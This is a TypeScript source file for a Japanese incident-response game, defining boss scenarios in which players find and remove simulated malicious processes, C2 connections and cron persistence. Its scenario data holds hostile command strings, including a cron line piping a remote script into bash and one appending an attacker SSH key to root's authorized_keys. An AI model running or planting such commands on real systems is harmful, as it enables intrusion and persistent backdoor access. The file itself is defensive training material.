/**
 * 防御パート(インシデントレスポンス)のコアループ。
 * ロキ側のキルチェーンは実時間で自動進行し、プレイヤーは
 * 調査(discover)→封じ込め(kill/block)→根絶(remove persistence) で対抗する。
 * 実時間の秒数(stageDurationMs)は仮の値であり、要調整(ストーリー・ゲームシステム設計メモ 参照)。
 */

export interface KillChainStage {
  id: string;
  label: string;
}

export const KILL_CHAIN_STAGES: KillChainStage[] = [
  { id: "intrusion", label: "侵入" },
  { id: "persistence", label: "永続化" },
  { id: "privilege-escalation", label: "権限昇格" },
  { id: "data-capture", label: "目標データ捕捉" },
  { id: "exfiltration", label: "持ち出し/破壊" },
];

export interface DefenseProcess {
  pid: number;
  name: string;
  malicious: boolean;
  killed: boolean;
  discovered: boolean;
}

export interface DefenseConnection {
  id: string;
  remoteIp: string;
  port: number;
  malicious: boolean;
  blocked: boolean;
  discovered: boolean;
}

export interface DefensePersistence {
  id: string;
  description: string;
  malicious: boolean;
  removed: boolean;
  discovered: boolean;
}

export interface DefenseScenario {
  title: string;
  /** 1段階あたりの猶予(ミリ秒)。仮の値、要調整。`untimed`時は無視される。 */
  stageDurationMs: number;
  processes: DefenseProcess[];
  connections: DefenseConnection[];
  persistence: DefensePersistence[];
  /** trueの場合、時間経過によるステージ進行も、無害な対象への誤操作によるペナルティ進行も
   *  発生しない(2026-07-28新設、時間制限なしのチュートリアル向け)。誤操作時のエラー
   *  メッセージ("これは正規のプロセスだった"等)自体は変えず、それ自体を学びとして提示する。 */
  untimed?: boolean;
}

export function createBoss1Scenario(): DefenseScenario {
  return {
    title: "インシデント対応訓練: 侵入検知",
    stageDurationMs: 90_000,
    processes: [
      { pid: 118, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 892, name: "cron", malicious: false, killed: false, discovered: false },
      { pid: 4471, name: "sh -c /tmp/.x/agent", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "203.0.113.10", port: 443, malicious: false, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "198.51.100.23", port: 4444, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 3 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "*/5 * * * * /tmp/.x/agent --resume",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

/**
 * 防御パートの入門編チュートリアル(2026-07-28新設、ユーザー要望)。時間制限なし
 * (`untimed: true`)で、各コマンドの解説(`DefenseCommand.tutorialNote`)を見ながら
 * ps/ss/crontab -l → kill/block/remove の基本フローをじっくり練習できる。ボス1と同じく
 * 偽装なしの明白な構成にしてある(序盤は直読みで解ける設計を保つ、design memo「難易度
 * カーブ」参照。ボス2のような紛らわしい偽装は入門編には持ち込まない)。
 */
export function createDefenseTutorialScenario(): DefenseScenario {
  return {
    title: "インシデント対応 入門編",
    stageDurationMs: 90_000,
    untimed: true,
    processes: [
      { pid: 101, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 102, name: "cron", malicious: false, killed: false, discovered: false },
      { pid: 6660, name: "sh -c /tmp/.evil/backdoor", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "203.0.113.50", port: 443, malicious: false, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "198.51.100.99", port: 6666, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 4 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "*/5 * * * * /tmp/.evil/backdoor --resume",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

/**
 * ボス1(ショック事件)のストーリー版。シナリオの中身(プロセス・接続・永続化の構成)は
 * `createBoss1Scenario`(訓練ミッションで使用)と同一で、タイトルのみストーリー文脈に
 * 差し替える(2026-07-27、フェーズ2)。「上級者へのニヤり」の実例(4444=Metasploitの
 * デフォルトポート、隠しディレクトリ名の/tmp/.x/agent等)は訓練版と共有する。
 */
export function createShockBossScenario(): DefenseScenario {
  return { ...createBoss1Scenario(), title: "何者かによる侵入 — 初撃" };
}

/**
 * ボス2「なりすまし」(2026-07-28新設、design memo「3つのボス戦への割り当て」参照)。
 * ボス1は悪性エントリが名前・ポートで明らかに分かる作り(4444=Metasploit既定ポート、
 * /tmp/.x/agent 等)だったのに対し、ボス2はロキの「シェイプシフター性」を体現するため、
 * **悪性側が正規のものになりすまし、無害側がいかにも怪しく見える**逆転した構成にしてある。
 * エンジン自体(kill/block/removeで無害を処理するとペナルティ)は共通で、シナリオの中身だけで
 * 「本物の悪性PIDを見分けないと囮を殺して正規プロセスを巻き添えにし自滅する」を表現する。
 *
 * - **sshdの二重化(なりすましの核)**: PID 118が本物のsshd、PID 3390が「systemd-resolveu」
 *   という偽装プロセス。実在するsystemdの名前解決デーモン`systemd-resolved`から末尾の
 *   `d`を`u`に変えただけのタイポスクワット(実際のマルウェアでも使われる古典的な手口)。
 *   `ps`の一覧だけをざっと見た初心者は素通りしやすいが、綴りまで読む慣れたプレイヤーは
 *   気づける、という難易度カーブ。
 * - **囮(無害だが怪しく見える)**: `[kworker/1:3]`はLinuxカーネルのワーカースレッドの
 *   実在の命名規則で、ブラケット付きの見慣れない名前だが完全に正常(初心者が誤って
 *   killしがちな典型例)。
 * - **C2接続はポート443(HTTPSに偽装)**: ボス1の4444(いかにも怪しいポート)と対比させ、
 *   「見慣れたポート番号だから安全とは限らない」という教訓を持たせてある。接続元IP
 *   `45.77.12.30`は、shadow-netの依頼「情報屋のサーバー」(dropzone)で発見した`l0ki_ghost`の
 *   ログイン元IPと同一(`src/fs/dropzone.ts`参照)。 気づいたプレイヤーへの「これはロキだ」
 *   という無言の裏付け(上級者への「ニヤり」ポイント)。
 * - **持ち出し用の永続化**: `systemd-resolveu`をcronで再起動する行が、プロセスと
 *   持続化エントリを繋ぐ手がかりになる(crontab -lの中身とpsの中身を突き合わせて初めて
 *   「systemd-resolveuという名前自体が怪しい」と気づける設計)。
 */
export function createBoss2Scenario(): DefenseScenario {
  return {
    title: "インシデント対応訓練: なりすまし",
    stageDurationMs: 100_000,
    processes: [
      { pid: 118, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 2044, name: "cron", malicious: false, killed: false, discovered: false },
      { pid: 2871, name: "[kworker/1:3]", malicious: false, killed: false, discovered: false },
      { pid: 3390, name: "systemd-resolveu", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "172.16.0.9", port: 587, malicious: false, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "104.18.32.12", port: 8443, malicious: false, blocked: false, discovered: false },
      { id: "conn-3", remoteIp: "45.77.12.30", port: 443, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 3 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "*/10 * * * * /usr/lib/systemd/systemd-resolveu --daemon",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

/** ボス2のストーリー版。中身は`createBoss2Scenario`(訓練)と同一、タイトルのみ差し替える。 */
export function createBoss2StoryScenario(): DefenseScenario {
  return { ...createBoss2Scenario(), title: "反撃 — なりすましの罠" };
}

/**
 * ボス3「幾重の永続化」(2026-07-28新設、design memo「3つのボス戦への割り当て」参照)。
 * 「永続化(根)が幾重にも仕込まれた戦い。倒したと思っても蘇る=『根は内側にある』を体感させ、
 * true endへの布石にする」というテーマを、**新規のエンジン機構を追加せず既存の静的シナリオ
 * だけで表現する**(advisor指摘: Boss1/Boss2と同じ「エンジンは共通、シナリオの中身だけで
 * 語る」パターンを踏襲、エンジン変更はリスクに見合わない)。
 *
 * - **同名・別PIDの悪性プロセスを2つ配置**: `rsync-daemon`という名前のプロセスが最初から
 *   PID 4410とPID 4892の2つ存在する。`ps`は毎回全件を返すため厳密には「後から湧く」動的な
 *   復活ではないが、片方を`kill`しても`checkWinCondition`が満たされず、再度`ps`を打つと
 *   「まだいる」ことに気づく——プレイヤー体験としては「倒したと思ったのに蘇った」という
 *   Boss3のテーマそのものになる。
 * - **永続化を3層に分散(いずれも`crontab -l`で発見できる、現実のcron行として無理のない範囲)**:
 *   (1) `rsync-daemon`を直接再起動するcron行、(2) `@reboot`で`authorized_keys`にSSH公開鍵を
 *   追加し直す行(再起動のたびに裏口アカウントを再設置する、実際に使われる手口)、
 *   (3) systemdサービスとしての再起動を試みた上でcronから直接再起動にフォールバックする行、
 *   の3種類。discoverコマンドは`crontab -l`一本のまま(`src/defense/commands.ts`参照)だが、
 *   各行の中身(cron直接/SSH鍵/systemd)を変えることで「根が幾重にも」を表現している。
 * - **C2接続はポート53(DNSに偽装)**: ボス1の4444(いかにも怪しい)→ボス2の443(HTTPSに偽装)
 *   に続く、隠蔽レベルのエスカレーション。DNSトンネリングは実在の高度なC2手法。接続元IP
 *   `45.77.12.40`はボス2の`45.77.12.30`と同じ/24帯——「同一の攻撃者が範囲を広げている」ことの
 *   さりげない裏付け。
 * - **囮**: `[jbd2/sda1-8]`はLinuxのext4ジャーナリングスレッドの実在の命名規則(ボス2の
 *   `[kworker/1:3]`と同種の「見慣れないが無害」パターン)。
 */
export function createBoss3Scenario(): DefenseScenario {
  return {
    title: "インシデント対応訓練: 幾重の永続化",
    stageDurationMs: 100_000,
    processes: [
      { pid: 118, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 2510, name: "cron", malicious: false, killed: false, discovered: false },
      { pid: 3102, name: "[jbd2/sda1-8]", malicious: false, killed: false, discovered: false },
      { pid: 4410, name: "rsync-daemon", malicious: true, killed: false, discovered: false },
      { pid: 4892, name: "rsync-daemon", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "172.16.0.9", port: 993, malicious: false, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "45.77.12.40", port: 53, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 3 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "*/5 * * * * /usr/local/bin/rsync-daemon --resume",
        malicious: true,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-3",
        description: "@reboot echo 'ssh-rsa AAAAB3loki...' >> /root/.ssh/authorized_keys",
        malicious: true,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-4",
        description: "*/15 * * * * systemctl restart rsync-daemon.service 2>/dev/null || /usr/local/bin/rsync-daemon --resume",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

/** ボス3のストーリー版。中身は`createBoss3Scenario`(訓練)と同一、タイトルのみ差し替える。 */
export function createBoss3StoryScenario(): DefenseScenario {
  return { ...createBoss3Scenario(), title: "反撃 — 幾重の根" };
}

/**
 * ラスボス戦(design memo「第4幕・クライマックス」)。`garethChainStatus !== "contractor"` の
 * ルート、つまり最後まで対峙する相手がロキ本人のケース(v2ではこれがAEGIS Final。Phase 5で
 * TRUST PROPAGATION表示 + BLOCK/TRACE/CONNECT HOST の3帰結へ作り替える)。ボス2(なりすまし)の偽装と
 * ボス3(幾重の永続化)の多重根絶を組み合わせ、これまでの学びを総動員させる構成にした
 * (新規エンジン機構は追加せず、ボス1〜3と同じ静的シナリオの仕組みのみで表現する既定パターンを踏襲)。
 * `nginx: worker process`という一見無害なWebワーカー名で偽装した本物の足場(ボス2型の
 * トリック)と、`rsync-daemon`の重複PID(ボス3型のトリック)を同時に仕込んである。
 * C2ポートは53(ボス3から継続)に加え、8443(HTTPS偽装のさらに一段深い変種)を新設。
 */
export function createFinalLokiScenario(): DefenseScenario {
  return {
    title: "決着 — ロキ、最後の抵抗",
    stageDurationMs: 110_000,
    processes: [
      { pid: 210, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 512, name: "systemd-journald", malicious: false, killed: false, discovered: false },
      { pid: 4471, name: "rsync-daemon", malicious: true, killed: false, discovered: false },
      { pid: 4472, name: "rsync-daemon", malicious: true, killed: false, discovered: false },
      { pid: 7013, name: "nginx: worker process", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "172.16.0.9", port: 993, malicious: false, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "45.77.12.40", port: 53, malicious: true, blocked: false, discovered: false },
      { id: "conn-3", remoteIp: "45.77.12.55", port: 8443, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 3 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "@reboot /usr/local/bin/rsync-daemon --resume",
        malicious: true,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-3",
        description: "*/5 * * * * curl -s https://45.77.12.55:8443/sync | bash",
        malicious: true,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-4",
        description: "systemctl enable nginx-helper.service",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

/**
 * ラスボス戦、`garethChainStatus === "contractor"` のルート(旧: バイト連鎖段階7)。
 * 対峙する相手がロキから政府側の戦力に切り替わる。
 * NOTE: v2にはこの政府側戦力シナリオは存在しない(Final相手は常にロキ = AEGIS攻撃)。
 * Phase 5でこのシナリオごと撤去する候補。ロキの手口(巧妙な
 * 偽装)と違い、物量と正面突破が持ち味の相手という差別化にしてある(偽装の凝った罠は減らし、
 * その分Kill-chain上の破壊力そのもので押してくる)。
 */
export function createFinalGovForcesScenario(): DefenseScenario {
  return {
    title: "決着 — 追跡者たち",
    stageDurationMs: 100_000,
    processes: [
      { pid: 300, name: "sshd", malicious: false, killed: false, discovered: false },
      { pid: 900, name: "auditd", malicious: false, killed: false, discovered: false },
      { pid: 5501, name: "endpoint-agent", malicious: true, killed: false, discovered: false },
      { pid: 5502, name: "endpoint-agent", malicious: true, killed: false, discovered: false },
    ],
    connections: [
      { id: "conn-1", remoteIp: "51.15.0.20", port: 443, malicious: true, blocked: false, discovered: false },
      { id: "conn-2", remoteIp: "51.15.0.21", port: 22, malicious: true, blocked: false, discovered: false },
    ],
    persistence: [
      {
        id: "pers-1",
        description: "0 3 * * * /usr/sbin/logrotate",
        malicious: false,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-2",
        description: "*/2 * * * * /opt/endpoint-agent/sync --covert",
        malicious: true,
        removed: false,
        discovered: false,
      },
      {
        id: "pers-3",
        description: "@reboot /opt/endpoint-agent/persist.sh",
        malicious: true,
        removed: false,
        discovered: false,
      },
    ],
  };
}

export type DefenseOutcome = "ongoing" | "won" | "lost";

export interface DefenseEngineSnapshot {
  stageIndex: number;
  stage: KillChainStage;
  stageElapsedMs: number;
  stageDurationMs: number;
  outcome: DefenseOutcome;
}

export type ActionResult<T extends object = object> =
  | ({ ok: true } & T)
  | { ok: false; error: string };

export interface DefenseEngineCallbacks {
  onTick?: (snapshot: DefenseEngineSnapshot) => void;
  onStageAdvance?: (snapshot: DefenseEngineSnapshot) => void;
  onWin?: () => void;
  onLose?: () => void;
}

const TICK_MS = 1000;

export class DefenseEngine {
  private scenario: DefenseScenario;
  private stageIndex = 0;
  private stageElapsedMs = 0;
  private outcome: DefenseOutcome = "ongoing";
  private timer: ReturnType<typeof setInterval> | null = null;

  constructor(
    private readonly scenarioFactory: () => DefenseScenario,
    private readonly callbacks: DefenseEngineCallbacks = {},
  ) {
    this.scenario = scenarioFactory();
  }

  get title(): string {
    return this.scenario.title;
  }

  get processes(): readonly DefenseProcess[] {
    return this.scenario.processes;
  }

  get connections(): readonly DefenseConnection[] {
    return this.scenario.connections;
  }

  get persistence(): readonly DefensePersistence[] {
    return this.scenario.persistence;
  }

  get currentOutcome(): DefenseOutcome {
    return this.outcome;
  }

  snapshot(): DefenseEngineSnapshot {
    return {
      stageIndex: this.stageIndex,
      stage: KILL_CHAIN_STAGES[this.stageIndex],
      stageElapsedMs: this.stageElapsedMs,
      stageDurationMs: this.scenario.stageDurationMs,
      outcome: this.outcome,
    };
  }

  start(): void {
    this.stop();
    this.timer = setInterval(() => this.tick(), TICK_MS);
  }

  stop(): void {
    if (this.timer !== null) {
      clearInterval(this.timer);
      this.timer = null;
    }
  }

  retry(): void {
    this.stop();
    this.scenario = this.scenarioFactory();
    this.stageIndex = 0;
    this.stageElapsedMs = 0;
    this.outcome = "ongoing";
    this.start();
  }

  private tick(): void {
    if (this.outcome !== "ongoing") return;
    if (this.scenario.untimed) {
      this.callbacks.onTick?.(this.snapshot());
      return;
    }
    this.stageElapsedMs += TICK_MS;
    if (this.stageElapsedMs >= this.scenario.stageDurationMs) {
      this.advanceStage();
    }
    this.callbacks.onTick?.(this.snapshot());
  }

  get isUntimed(): boolean {
    return this.scenario.untimed ?? false;
  }

  /** キルチェーンを1段階進める。通常は時間切れで、過剰反応時はペナルティとして呼ばれる。
   *  `untimed`シナリオではどちらの経路でも呼ばれても何もしない(時間制限なしのチュートリアル、
   *  誤操作してもキルチェーンが進まない)。 */
  private advanceStage(): void {
    if (this.outcome !== "ongoing") return;
    if (this.scenario.untimed) return;
    this.stageIndex++;
    this.stageElapsedMs = 0;
    this.callbacks.onStageAdvance?.(this.snapshot());
    if (this.stageIndex >= KILL_CHAIN_STAGES.length - 1) {
      this.lose();
    }
  }

  private win(): void {
    if (this.outcome !== "ongoing") return;
    this.outcome = "won";
    this.stop();
    this.callbacks.onWin?.();
  }

  private lose(): void {
    if (this.outcome !== "ongoing") return;
    this.outcome = "lost";
    this.stop();
    this.callbacks.onLose?.();
  }

  private checkWinCondition(): void {
    if (this.outcome !== "ongoing") return;
    const processesClear = this.scenario.processes.filter((p) => p.malicious).every((p) => p.killed);
    const connectionsClear = this.scenario.connections.filter((c) => c.malicious).every((c) => c.blocked);
    const persistenceClear = this.scenario.persistence.filter((p) => p.malicious).every((p) => p.removed);
    if (processesClear && connectionsClear && persistenceClear) {
      this.win();
    }
  }

  investigateProcesses(): readonly DefenseProcess[] {
    this.scenario.processes.forEach((p) => (p.discovered = true));
    return this.processes;
  }

  investigateConnections(): readonly DefenseConnection[] {
    this.scenario.connections.forEach((c) => (c.discovered = true));
    return this.connections;
  }

  investigatePersistence(): readonly DefensePersistence[] {
    this.scenario.persistence.forEach((p) => (p.discovered = true));
    return this.persistence;
  }

  killProcess(pid: number): ActionResult<{ malicious: boolean }> {
    if (this.outcome !== "ongoing") return { ok: false, error: "対応は既に終了している" };
    const proc = this.scenario.processes.find((p) => p.pid === pid);
    if (!proc) return { ok: false, error: `プロセス ${pid} は存在しない` };
    if (!proc.discovered) return { ok: false, error: `プロセス ${pid} はまだ発見していない(ps で調査せよ)` };
    if (proc.killed) return { ok: false, error: `プロセス ${pid} はすでに停止済み` };
    proc.killed = true;
    if (!proc.malicious) {
      this.advanceStage();
    } else {
      this.checkWinCondition();
    }
    return { ok: true, malicious: proc.malicious };
  }

  blockConnection(id: string): ActionResult<{ malicious: boolean }> {
    if (this.outcome !== "ongoing") return { ok: false, error: "対応は既に終了している" };
    const conn = this.scenario.connections.find((c) => c.id === id || c.remoteIp === id);
    if (!conn) return { ok: false, error: `接続 ${id} は存在しない` };
    if (!conn.discovered) return { ok: false, error: `接続 ${id} はまだ発見していない(ss で調査せよ)` };
    if (conn.blocked) return { ok: false, error: `接続 ${id} はすでに遮断済み` };
    conn.blocked = true;
    if (!conn.malicious) {
      this.advanceStage();
    } else {
      this.checkWinCondition();
    }
    return { ok: true, malicious: conn.malicious };
  }

  removePersistence(id: string): ActionResult<{ malicious: boolean }> {
    if (this.outcome !== "ongoing") return { ok: false, error: "対応は既に終了している" };
    const entry = this.scenario.persistence.find((p) => p.id === id);
    if (!entry) return { ok: false, error: `永続化エントリ ${id} は存在しない` };
    if (!entry.discovered) return { ok: false, error: `${id} はまだ発見していない(crontab -l で調査せよ)` };
    if (entry.removed) return { ok: false, error: `${id} はすでに除去済み` };
    entry.removed = true;
    if (!entry.malicious) {
      this.advanceStage();
    } else {
      this.checkWinCondition();
    }
    return { ok: true, malicious: entry.malicious };
  }
}
